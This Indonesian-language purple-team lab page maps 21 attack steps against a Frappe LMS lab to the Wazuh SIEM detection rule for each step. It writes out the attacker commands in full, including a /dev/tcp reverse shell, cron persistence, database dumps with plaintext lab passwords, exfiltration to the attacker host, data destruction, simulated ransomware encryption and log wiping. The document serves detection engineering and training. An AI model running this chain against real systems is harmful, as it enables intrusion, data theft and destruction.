# 05 — Sudut Pandang Total: Aksi Penyerang vs Deteksi SOC (Per Langkah 01–21)

Versi web interaktif (lengkap dengan tampilan kartu berdampingan & gambar): **[05-total.html](05-total.html)**.

Halaman ini menyatukan sudut pandang **Penyerang (Red Team)** dan **SOC / Wazuh SIEM (Blue Team)** secara **berdampingan per langkah** sehingga hubungan sebab-akibat teknis, jalur log yang menangkap, serta batas visibilitas setiap fase terlihat jelas.

Navigasi: [03 Penyerang (Red Team)](03-redteam.md) · [04 SOC / Blue Team](04-soc.md) · **05 Total Per Langkah** · [06 Instalasi OVA](06-instalasi.md)

## Fase 1 — Reconnaissance & Information Disclosure (Langkah 01–06)

### Langkah 01 — Port Scanning (Nmap) <-> Wazuh Rule `100109`
- **Red Team (Aksi):** Memindai port terbuka dan versi layanan pada server target LMS — `nmap -sV -sC 10.10.206.21`
- **SOC / Wazuh (Deteksi):** Rule `100100, 100101, 100109` via `Nginx Access Log, WAF ModSecurity (waf-audit.log)`. Relasi Parent–Child: Parent Rule menangkap seluruh trafik HTTP/WAF umum, sedangkan Child Rule (100109) menyaring probe HTTP dari Nmap (-sV / -sC) yang membawa User-Agent Nmap Scripting Engine maupun path uji /nmaplowercheck.

| Bukti Eksekusi Penyerang | Bukti Deteksi Wazuh SIEM |
|---|---|
| ![Attack 01](assets/results/s01-attack-1.png) | ![Wazuh 01](assets/results/s01-wazuh-1.png) |

### Langkah 02 — Technology Fingerprinting (WhatWeb) <-> Wazuh Rule `100103`
- **Red Team (Aksi):** Mengidentifikasi teknologi web server, framework, dan header aplikasi — `whatweb -v http://10.10.206.21`
- **SOC / Wazuh (Deteksi):** Rule `100103` via `Nginx Access Log, WAF ModSecurity (waf-audit.log)`. Relasi Parent–Child: Parent Rule menangkap seluruh trafik HTTP/WAF umum, sedangkan Child Rule (100103) menyaring permintaan yang membawa identitas WhatWeb/<versi> pada header User-Agent.

| Bukti Eksekusi Penyerang | Bukti Deteksi Wazuh SIEM |
|---|---|
| ![Attack 02](assets/results/s02-attack-1.png) | ![Wazuh 02](assets/results/s02-wazuh-1.png) |

### Langkah 03 — Web Vulnerability Scanning (Nikto) <-> Wazuh Rule `100104`
- **Red Team (Aksi):** Memindai kerentanan web, misconfig, dan file sensitif pada server — `nikto -h http://10.10.206.21`
- **SOC / Wazuh (Deteksi):** Rule `100104` via `Nginx Access Log, WAF ModSecurity (waf-audit.log)`. Relasi Parent–Child: Menurunkan Parent Rule bawaan Wazuh 31104 (common web attack) dan WAF 100011 agar ribuan probe kerentanan dari Nikto diklasifikasikan secara spesifik ke Child Rule 100104.

| Bukti Eksekusi Penyerang | Bukti Deteksi Wazuh SIEM |
|---|---|
| ![Attack 03](assets/results/s03-attack-1.png) | ![Wazuh 03](assets/results/s03-wazuh-1.png) |

### Langkah 04 — Directory Brute-Force (Gobuster) <-> Wazuh Rule `100105`
- **Red Team (Aksi):** Menemukan direktori dan path tersembunyi pada web LMS — `gobuster dir -u http://10.10.206.21 -w /usr/share/wordlists/dirb/common.txt`
- **SOC / Wazuh (Deteksi):** Rule `100105` via `Nginx Access Log (31151), WAF ModSecurity (waf-audit.log)`. Relasi Parent–Child: Selain memeriksa User-Agent (gobuster/3.8.2) dari log Nginx/WAF, rule ini menjadikan 31151 sebagai Parent Rule agar lonjakan ratusan error 404 dari wordlist tetap tertangkap sebagai directory brute-force.

| Bukti Eksekusi Penyerang | Bukti Deteksi Wazuh SIEM |
|---|---|
| ![Attack 04](assets/results/s04-attack-1.png) | ![Wazuh 04](assets/results/s04-wazuh-1.png) |

### Langkah 05 — API Endpoint Enumeration (ffuf) <-> Wazuh Rule `100106`
- **Red Team (Aksi):** Mengenumerasi endpoint API internal Frappe LMS yang dapat diakses — `ffuf -u http://10.10.206.21/api/method/lms.lms.api.FUZZ -w lms_methods.txt`
- **SOC / Wazuh (Deteksi):** Rule `100106, 100108, 100116` via `Nginx Access Log, WAF ModSecurity (waf-audit.log)`. Relasi Parent–Child: Child Rule menyaring trafik HTTP/WAF dari aktivitas fuzzing endpoint /api/method/lms.lms.api.FUZZ yang mengirimkan User-Agent bawaan Fuzz Faster U Fool v2.1.0-dev.

| Bukti Eksekusi Penyerang | Bukti Deteksi Wazuh SIEM |
|---|---|
| ![Attack 05](assets/results/s05-attack-1.png) | ![Wazuh 05](assets/results/s05-wazuh-1.png) |

### Langkah 06 — Information Disclosure (Kebocoran Endpoint API LMS) <-> Wazuh Rule `100107`
- **Red Team (Aksi):** Mengambil default password dan format akun mahasiswa tanpa autentikasi (CWE-200) — `curl -s http://10.10.206.21/api/method/lms.lms.api.get_lms_settings`
- **SOC / Wazuh (Deteksi):** Rule `100107` via `Nginx Access Log (nginx-access.log)`. Relasi Parent–Child: Permintaan HTTP biasa yang di-decode oleh Parent Rule Nginx dinaikkan menjadi alert Level 10 oleh Child Rule karena menyasar endpoint sensitif tanpa autentikasi.

| Bukti Eksekusi Penyerang | Bukti Deteksi Wazuh SIEM |
|---|---|
| ![Attack 06](assets/results/s06-attack-1.png) | ![Wazuh 06](assets/results/s06-wazuh-1.png) |

## Fase 2 & 3 — Initial Access via Leaked Credentials (Langkah 07)

### Langkah 07 — Initial Access - Login Akun Mahasiswa (Kredensial Bocor) <-> Wazuh Rule `100202`
- **Red Team (Aksi):** Masuk ke portal LMS memakai kredensial default yang bocor dari Fase 1 — `POST http://10.10.206.21/api/method/login (adi.fajarwati220696@student.univ-xyz.ac.id / Mahasiswa123!)`
- **SOC / Wazuh (Deteksi):** Rule `100201, 100202` via `Nginx Access Log (nginx-access.log)`. Relasi Parent–Child: Login berhasil biasa (100201) hanya bernilai Level 5 karena juga dilakukan pengguna normal, namun ketika berkorelasi dengan akses get_lms_settings sebelumnya dari IP yang sama, Child Rule 100202 langsung mengangkatnya menjadi Level 12 (Attack Chain Fase 1 ke Fase 3).

| Bukti Eksekusi Penyerang | Bukti Deteksi Wazuh SIEM |
|---|---|
| ![Attack 07](assets/results/s07-attack-1.png) | ![Wazuh 07](assets/results/s07-wazuh-1.png) |

## Fase 4A — Privilege Escalation: Broken Access Control (Langkah 08)

### Langkah 08 — Broken Access Control / BAC (Mass Assignment & Role Escalation) <-> Wazuh Rule `100301`
- **Red Team (Aksi):** Menaikkan hak akses akun Mahasiswa menjadi Instructor via injeksi field roles (CWE-285) — `fetch("http://10.10.206.21/api/method/lms.lms.api.update_profile_settings", {method:"POST", body:'{"settings":"{\"roles\":[\"Instructor\"]}"}'})`
- **SOC / Wazuh (Deteksi):** Rule `100300, 100301` via `WAF ModSecurity (10701 / 10702)`. Relasi Parent–Child: Log akses Nginx biasa tidak menyimpan isi body JSON POST, sehingga deteksi diturunkan dari Parent Rule WAF ModSecurity (100011 — Level 0) yang memeriksa payload permintaan.

| Bukti Eksekusi Penyerang | Bukti Deteksi Wazuh SIEM |
|---|---|
| ![Attack 08](assets/results/s08-attack-1.png) | ![Wazuh 08](assets/results/s08-wazuh-1.png) |

## Fase 4B — Exploitation: Jinja2 SSTI pada Laporan PDF & Reverse Shell (Langkah 09–10)

### Langkah 09 — Server-Side Template Injection / SSTI (Jinja2) <-> Wazuh Rule `100401`
- **Red Team (Aksi):** Mengeksekusi kode Python arbitrer di server melalui template Jinja2 tanpa sanitasi (CVE-2019-8341) — `Payload {{7*7}} & {% set x=self._TemplateReference__context...Popen(...) %} di Laporan Akademik (Generate PDF)`
- **SOC / Wazuh (Deteksi):** Rule `100401, 100403` via `Nginx Access Log, WAF ModSecurity (934180 / 934200 / 10710)`. Relasi Parent–Child: Menggabungkan Parent Rule Nginx (untuk payload di URL/query) dan WAF ModSecurity (untuk payload di dalam body JSON POST).

| Bukti Eksekusi Penyerang | Bukti Deteksi Wazuh SIEM |
|---|---|
| ![Attack 09](assets/results/s09-attack-1.png) | ![Wazuh 09](assets/results/s09-wazuh-1.png) |

### Langkah 10 — Reverse Shell & Remote Code Execution (RCE) <-> Wazuh Rule `100402`
- **Red Team (Aksi):** Membuka sesi shell interaktif dari container LMS ke mesin penyerang (Kali) — `bash -i >& /dev/tcp/10.10.0.5/4444 0>&1`
- **SOC / Wazuh (Deteksi):** Rule `100402` via `Auditd (teks & HEX), Bash Trap, Firewall Egress (LMS-EGRESS), Suricata (eve.json)`. Relasi Parent–Child: Child Rule menyatukan empat lapis telemetri (kernel, shell container, firewall host, dan IDS jaringan) serta menerjemahkan argumen HEX dari Parent Rule Auditd.

| Bukti Eksekusi Penyerang | Bukti Deteksi Wazuh SIEM |
|---|---|
| ![Attack 10](assets/results/s10-attack-1.png) | ![Wazuh 10](assets/results/s10-wazuh-1.png) |

## Fase 5 — Post-Exploitation, Credential Harvesting & Persistence (Langkah 11–13)

### Langkah 11 — Post-Exploitation System Enumeration (Internal Recon) <-> Wazuh Rule `100501`
- **Red Team (Aksi):** Mengetahui identitas user, hak akses, hostname, dan lingkungan container target — `whoami; id; hostname; uname -a`
- **SOC / Wazuh (Deteksi):** Rule `100501` via `Auditd, Bash Trap (lms-bashtrap)`. Relasi Parent–Child: Parent Rule (100012–100015) menangkap seluruh log eksekusi perintah mentah (Level 0), sedangkan Child Rule (100501) menyaring perintah berpola enumerasi pasca-eksploitasi menjadi alert Level 9.

| Bukti Eksekusi Penyerang | Bukti Deteksi Wazuh SIEM |
|---|---|
| ![Attack 11](assets/results/s11-attack-1.png) | ![Wazuh 11](assets/results/s11-wazuh-1.png) |

### Langkah 12 — Credential Harvesting (Pembacaan site_config.json) <-> Wazuh Rule `100502`
- **Red Team (Aksi):** Mencuri kredensial MariaDB, PostgreSQL, dan secret key dalam bentuk plaintext (CWE-312) — `cat ~/frappe-bench/sites/lms.localhost/site_config.json`
- **SOC / Wazuh (Deteksi):** Rule `100502` via `Auditd (teks, HEX, lms_cred), Bash Trap, Wazuh FIM (Syscheck)`. Relasi Parent–Child: Mengorelasikan pembacaan perintah (Bash Trap), akses syscall file (Auditd), dan modifikasi integritas file (FIM 550) ke dalam satu Child Rule.

| Bukti Eksekusi Penyerang | Bukti Deteksi Wazuh SIEM |
|---|---|
| ![Attack 12](assets/results/s12-attack-1.png) | ![Wazuh 12](assets/results/s12-wazuh-1.png) |

### Langkah 13 — Persistence via Crontab <-> Wazuh Rule `100503`
- **Red Team (Aksi):** Mempertahankan akses reverse shell secara otomatis setiap menit jika koneksi terputus — `echo "* * * * * bash -i >& /dev/tcp/10.10.0.5/4444 0>&1" | crontab -`
- **SOC / Wazuh (Deteksi):** Rule `100503` via `Auditd (lms_cron), Bash Trap, Wazuh FIM (Syscheck)`. Relasi Parent–Child: Baik perintah pemasangan crontab - di shell maupun penambahan file jadwal baru yang ditangkap Parent Rule FIM (554) langsung dinaikkan menjadi alert Level 13.

| Bukti Eksekusi Penyerang | Bukti Deteksi Wazuh SIEM |
|---|---|
| ![Attack 13](assets/results/s13-attack-1.png) | ![Wazuh 13](assets/results/s13-wazuh-1.png) |

## Fase 6 — Lateral Movement & Dual Database Collection (Langkah 14–15)

### Langkah 14 — MariaDB Enumeration & Credential Dump (tabUser / __Auth) <-> Wazuh Rule `100601`
- **Red Team (Aksi):** Mengenumerasi tabel internal Frappe serta mengambil data akun dan hash password user — `mysql -h mariadb -u _52200cc50a88a5e9 -pLpjhd1ntrNjRN28e _52200cc50a88a5e9 -e "SHOW TABLES; SELECT name, email FROM tabUser; SELECT * FROM __Auth;"`
- **SOC / Wazuh (Deteksi):** Rule `100601` via `Auditd, Bash Trap, MariaDB Audit (server_audit.log)`. Relasi Parent–Child: Kueri operasional Frappe sehari-hari pada Parent Rule 100017 tetap berada di Level 0 (karena menggunakan klausa WHERE), sedangkan kueri dump massal pada tabel akun (tabUser) dan hash password (__Auth) diangkat oleh Child Rule ke Level 12.

| Bukti Eksekusi Penyerang | Bukti Deteksi Wazuh SIEM |
|---|---|
| ![Attack 14](assets/results/s14-attack-1.png) | ![Wazuh 14](assets/results/s14-wazuh-1.png) |

### Langkah 15 — Lateral Movement & Dump PostgreSQL SkyLearn (10.10.0.3) <-> Wazuh Rule `100602`
- **Red Team (Aksi):** Berpindah ke server database akademik (10.10.0.3) dan mendump 5.000 data mahasiswa & 30.000 nilai (CWE-284) — `PGPASSWORD='SkyL3arn@ppP4ss' psql -h 10.10.0.3 -U skylearn_app -d skylearn_corp -c "\dt" && pg_dump -h 10.10.0.3 -U skylearn_app skylearn_corp > /tmp/loot_skylearn_full.sql`
- **SOC / Wazuh (Deteksi):** Rule `100602` via `Auditd, Bash Trap, PostgreSQL (pglog), Suricata (eve.json)`. Relasi Parent–Child: Memadukan telemetri host asal (lms-vm), jaringan antar-VM (Suricata), dan server tujuan (db-vm 10.10.0.3 via Parent Rule 100016).

| Bukti Eksekusi Penyerang | Bukti Deteksi Wazuh SIEM |
|---|---|
| ![Attack 15](assets/results/s15-attack-1.png) | ![Wazuh 15](assets/results/s15-wazuh-1.png) |

## Fase 7 — Actions on Objectives: Exfiltration, Destruction & Cover Tracks (Langkah 16–21)

### Langkah 16 — Data Staging & Archiving di /tmp <-> Wazuh Rule `100701`
- **Red Team (Aksi):** Mengumpulkan dan mengarsipkan seluruh hasil dump database sebelum dienkripsi & dieksfiltrasi — `tar czf /tmp/loot_all.tar.gz -C /tmp loot_mariadb.txt loot_skylearn_full.sql loot_mahasiswa.csv loot_nilai.csv loot_dosen.csv`
- **SOC / Wazuh (Deteksi):** Rule `100701` via `Auditd, Bash Trap, Wazuh FIM (/tmp)`. Relasi Parent–Child: Baik perintah kompilasi arsip di shell maupun kemunculan fisik berkas hasil dump pada Parent Rule FIM (554) dikorelasikan oleh Child Rule sebagai aktivitas pengumpulan data (Data Staging) sebelum eksfiltrasi.

| Bukti Eksekusi Penyerang | Bukti Deteksi Wazuh SIEM |
|---|---|
| ![Attack 16](assets/results/s16-attack-1.png) | ![Wazuh 16](assets/results/s16-wazuh-1.png) |

### Langkah 17 — Simulasi Ransomware - Enkripsi Data (OpenSSL AES-256) <-> Wazuh Rule `100702`
- **Red Team (Aksi):** Mengenkripsi arsip data hasil curian sebagai bagian dari simulasi ransomware — `openssl enc -aes-256-cbc -salt -pbkdf2 -in /tmp/loot_all.tar.gz -out /tmp/loot_encrypted.bin -pass pass:Str0ngP@ssw0rd2026`
- **SOC / Wazuh (Deteksi):** Rule `100702` via `Auditd (teks & HEX), Bash Trap`. Relasi Parent–Child: Dari seluruh perintah yang ditangkap Parent Rule pada service account frappe, pemanggilan enkripsi file simetris langsung dinaikkan oleh Child Rule ke Level 15 karena bukan perilaku normal layanan web dan menandakan fase Impact ransomware.

| Bukti Eksekusi Penyerang | Bukti Deteksi Wazuh SIEM |
|---|---|
| ![Attack 17](assets/results/s17-attack-1.png) | ![Wazuh 17](assets/results/s17-wazuh-1.png) |

### Langkah 18 — Data Exfiltration (Eksfiltrasi Data Terenkripsi) <-> Wazuh Rule `100703`
- **Red Team (Aksi):** Mengirimkan file hasil dump terenkripsi keluar dari container LMS ke mesin penyerang — `cat /tmp/loot_encrypted.bin > /dev/tcp/10.10.0.5/5555`
- **SOC / Wazuh (Deteksi):** Rule `100703` via `Auditd, Bash Trap, Firewall Egress (DPT=5555), Suricata (eve.json)`. Relasi Parent–Child: Child Rule menutup celah eksfiltrasi living-off-the-land (tanpa tool tambahan seperti curl/scp) dengan menggabungkan bukti pembacaan file di host dan bukti aliran data keluar port 5555 di firewall serta Suricata.

| Bukti Eksekusi Penyerang | Bukti Deteksi Wazuh SIEM |
|---|---|
| ![Attack 18](assets/results/s18-attack-1.png) | ![Wazuh 18](assets/results/s18-wazuh-1.png) |

### Langkah 19 — Database Destruction (TRUNCATE PostgreSQL & DELETE MariaDB) <-> Wazuh Rule `100704`
- **Red Team (Aksi):** Menghapus seluruh data akademik di PostgreSQL dan seluruh akun user LMS di MariaDB — `TRUNCATE mahasiswa, nilai_akademik, dosen CASCADE; / DELETE FROM tabUser WHERE name != 'Administrator';`
- **SOC / Wazuh (Deteksi):** Rule `100704` via `Auditd, Bash Trap, PostgreSQL (pglog), MariaDB Audit (server_audit.log)`. Relasi Parent–Child: Dipisahkan secara tegas dari rule dump database (100601 & 100602) sehingga satu perintah penghapusan data akademik maupun akun pengguna langsung terklasifikasi sebagai Data Destruction (Level 15) tanpa memicu alert ganda.

| Bukti Eksekusi Penyerang | Bukti Deteksi Wazuh SIEM |
|---|---|
| ![Attack 19](assets/results/s19-attack-1.png) | ![Wazuh 19](assets/results/s19-wazuh-1.png) |

### Langkah 20 — Pembuatan Ransom Note (RANSOM_NOTE.txt) <-> Wazuh Rule `100705`
- **Red Team (Aksi):** Meninggalkan pesan tebusan RANSOM_NOTE.txt pada direktori situs lms.localhost / /tmp — `cat > /tmp/RANSOM_NOTE.txt <<'EOF' ... YOUR DATA HAS BEEN ENCRYPTED ... EOF`
- **SOC / Wazuh (Deteksi):** Rule `100705` via `Auditd, Bash Trap, Wazuh FIM (Syscheck)`. Relasi Parent–Child: Mendeteksi penjatuhan catatan tebusan dari dua sisi sekaligus — saat perintah penulisan dijalankan di shell (Parent Rule Auditd/Bash Trap) dan saat berkas fisiknya muncul atau berubah di sistem file (Parent Rule FIM 554/550).

| Bukti Eksekusi Penyerang | Bukti Deteksi Wazuh SIEM |
|---|---|
| ![Attack 20](assets/results/s20-attack-1.png) | ![Wazuh 20](assets/results/s20-wazuh-1.png) |

### Langkah 21 — Anti-Forensics / Cover Tracks (Hapus Jejak & Log) <-> Wazuh Rule `100706`
- **Red Team (Aksi):** Menghapus riwayat perintah shell, mengosongkan log aplikasi, menghapus file sementara, dan mencabut cron — `history -c; export HISTFILE=/dev/null; > ~/frappe-bench/logs/worker.log; rm -f /tmp/loot_*; crontab -r`
- **SOC / Wazuh (Deteksi):** Rule `100706` via `Auditd (lms_logs & rm), Bash Trap`. Relasi Parent–Child: Meskipun penyerang menghapus artefak lokal dan mematikan trap di tahap akhir, perintah penghapusan tersebut sudah lebih dulu ditangkap Parent Rule dan dikirim real-time ke Wazuh Manager sehingga terekam sebagai bukti anti-forensics pada Child Rule 100706.

| Bukti Eksekusi Penyerang | Bukti Deteksi Wazuh SIEM |
|---|---|
| ![Attack 21](assets/results/s21-attack-1.png) | ![Wazuh 21](assets/results/s21-wazuh-1.png) |
